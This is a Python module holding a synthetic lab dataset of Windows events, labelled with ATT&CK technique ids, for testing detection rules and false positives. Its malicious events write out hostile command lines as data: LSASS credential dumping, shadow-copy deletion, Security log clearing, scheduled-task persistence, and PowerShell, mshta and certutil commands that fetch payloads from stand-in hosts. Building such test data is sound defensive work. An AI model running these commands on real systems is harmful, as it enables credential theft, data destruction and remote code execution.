"""Labelled LAB dataset for detection rule testing. Synthetic, clearly identified, never stored as telemetry.

Each event carries `labels` (ATT&CK technique ids it represents). A rule's expected matches are the events whose
labels intersect the rule's technique tags. Benign events (labels=[]) measure false positives.
"""
from __future__ import annotations

from datetime import datetime, timedelta, timezone

BASE = datetime(2026, 1, 15, 9, 0, tzinfo=timezone.utc)


def _e(i: int, minutes: int, labels: list[str], **kw) -> dict:
    return {"id": f"lab-{i}", "ts": BASE + timedelta(minutes=minutes), "source": "lab", "labels": labels, **kw}


LAB_EVENTS: list[dict] = [
    # benign process activity
    _e(1, 0, [], category="process", host="ws-01", user="CORP\\alice", process_name="powershell.exe", parent_process="explorer.exe",
       command_line="powershell.exe -NoProfile Get-ChildItem C:\\Users\\alice"),
    _e(2, 1, [], category="process", host="ws-01", user="CORP\\alice", process_name="winword.exe", parent_process="explorer.exe",
       command_line="\"C:\\Program Files\\Microsoft Office\\WINWORD.EXE\" report.docx"),
    _e(3, 2, [], category="process", host="srv-01", user="NT AUTHORITY\\SYSTEM", process_name="powershell.exe", parent_process="ccmexec.exe",
       command_line="powershell.exe -ExecutionPolicy Bypass -File C:\\Windows\\CCM\\inventory.ps1"),
    _e(4, 3, [], category="process", host="ws-02", user="CORP\\bob", process_name="certutil.exe", parent_process="cmd.exe",
       command_line="certutil -hashfile setup.msi SHA256"),
    # malicious
    _e(10, 10, ["T1059.001", "T1027"], category="process", host="ws-03", user="CORP\\carol", process_name="powershell.exe", parent_process="winword.exe",
       command_line="powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"),
    _e(11, 10, ["T1566.001", "T1204"], category="process", host="ws-03", user="CORP\\carol", process_name="cmd.exe", parent_process="winword.exe",
       command_line="cmd.exe /c powershell -nop -w hidden -enc SQBFAFgA"),
    _e(12, 12, ["T1059.001", "T1105"], category="process", host="ws-03", user="CORP\\carol", process_name="powershell.exe", parent_process="cmd.exe",
       command_line="powershell -w hidden IEX (New-Object Net.WebClient).DownloadString('http://update-check.example/a.ps1')"),
    _e(13, 20, ["T1003.001", "T1003"], category="process", host="srv-02", user="CORP\\svc-backup", process_name="rundll32.exe", parent_process="cmd.exe",
       command_line="rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\lsass.dmp full"),
    _e(14, 22, ["T1003.001", "T1003"], category="process", host="srv-02", user="CORP\\svc-backup", process_name="procdump64.exe", parent_process="cmd.exe",
       command_line="procdump64.exe -accepteula -ma lsass.exe C:\\Temp\\l.dmp"),
    _e(15, 30, ["T1490", "T1486"], category="process", host="srv-03", user="CORP\\admin2", process_name="vssadmin.exe", parent_process="cmd.exe",
       command_line="vssadmin.exe delete shadows /all /quiet"),
    _e(16, 31, ["T1070.001"], category="process", host="srv-03", user="CORP\\admin2", process_name="wevtutil.exe", parent_process="cmd.exe",
       command_line="wevtutil cl Security"),
    _e(17, 33, ["T1053.005"], category="process", host="ws-03", user="CORP\\carol", process_name="schtasks.exe", parent_process="powershell.exe",
       command_line="schtasks /create /tn Updater /tr C:\\Users\\carol\\AppData\\Local\\Temp\\u.exe /sc onlogon"),
    _e(18, 35, ["T1218.005", "T1218"], category="process", host="ws-04", user="CORP\\dave", process_name="mshta.exe", parent_process="explorer.exe",
       command_line="mshta.exe http://cdn-files.example/payload.hta"),
    _e(19, 36, ["T1105"], category="process", host="ws-04", user="CORP\\dave", process_name="certutil.exe", parent_process="cmd.exe",
       command_line="certutil.exe -urlcache -split -f http://cdn-files.example/x.exe C:\\Users\\Public\\x.exe"),
] + [
    _e(40 + i, 40 + i, ["T1110", "T1110.003"], category="logon", host="dc-01", user=f"CORP\\user{i}", src_ip="10.20.0.99",
       action="winsec_4625_type3") for i in range(10)
]


def lab_events_for_rule(rule) -> tuple[list[dict], list[str]]:
    techniques = {t.upper() for t in (rule.mitre_techniques or [])}
    parents = {t.split(".")[0] for t in techniques}
    expected = [e["id"] for e in LAB_EVENTS if any(l in techniques or l.split(".")[0] in techniques for l in e["labels"])]
    if not expected and parents:
        expected = [e["id"] for e in LAB_EVENTS if any(l.split(".")[0] in parents for l in e["labels"])]
    events = [{k: v for k, v in e.items() if k != "labels"} for e in LAB_EVENTS]
    return events, expected
